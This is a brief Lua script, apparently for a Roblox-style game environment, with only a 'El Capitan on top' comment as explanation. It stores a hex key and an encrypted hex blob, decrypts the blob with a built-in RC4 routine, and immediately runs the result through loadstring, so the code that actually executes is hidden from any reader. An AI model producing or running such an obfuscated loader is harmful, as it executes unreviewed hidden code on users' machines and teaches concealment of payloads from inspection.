--[[ ⚓ El Capitan on top ]]
local k="8b3bc109fec49bb3d928471a9cf4764917dedf92bafdd0bc7498806933f6fc9e"
local d="8a1f86cec1370485b60845795a2273a0cc420f7f8c4da0e9136d0ab4c876a293ea23096eac34f88cfed12a27355af203af901b7769f98185ef78e8cd94e906652f34d2f585d5c5fef3630a62c27c023194a0e33e14ad791c3cae1ff137965a274bbf2fa4ed3d222a0479c8e14e3a915aeb6b6e4c5d8d25632b1629c352bb6d72c9cfbe863929057ef3b46de64ed88878e30dd9d1ed7e294b7d99b58d898bea2f9b1c96f0b4b8fb7fdb49dd6d9d1856271ab816847310666deeefb8e977db1eb3547062e61e941b9b2a6ae7e93220401fa11047ffc9c620d13c796dff161e5a806e396b9e1afc1e9f6e2f29a6f00dc077eec9ab1e6f5ef293108363621505b58f2eac87a013377a7da28b485db9f89e51718592d3a7dda3193b9f25536e37555a086c"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
